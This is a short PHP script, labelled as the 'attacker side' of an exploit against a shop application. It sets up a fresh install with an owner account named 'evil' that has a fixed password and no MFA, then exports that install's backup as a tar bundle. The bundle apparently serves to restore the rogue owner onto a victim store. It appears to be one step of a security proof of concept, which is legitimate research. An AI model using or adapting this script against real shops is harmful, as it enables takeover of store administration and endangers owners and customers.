<?php
// Attacker side: a fresh install of the same release with an owner account "evil" (no MFA); its backup as a bundle (tar).
// usage: php evil_bundle.php EVILSHOP OUT.tar
chdir($argv[1]); require 'src/autoload.php';
Bootstrap::initStoreContext('/', '127.0.0.1');
if (!AdminIdentity::accountByUsername('evil')) AdminIdentity::create('evil', 'Evil-owner-password-1', 'owner', false);
BackupService::init(Db::get(), null, getcwd());
$meta = BackupService::create(['label' => 'manual']);
$members = BackupBundle::open((string)$meta['remote_path']);
$out = fopen($argv[2], 'wb'); BackupBundle::write($members, $out); fclose($out); BackupBundle::close($members);
echo "bundle ", $argv[2], " (", filesize($argv[2]), " bytes) of ", $meta['remote_path'], "\n";
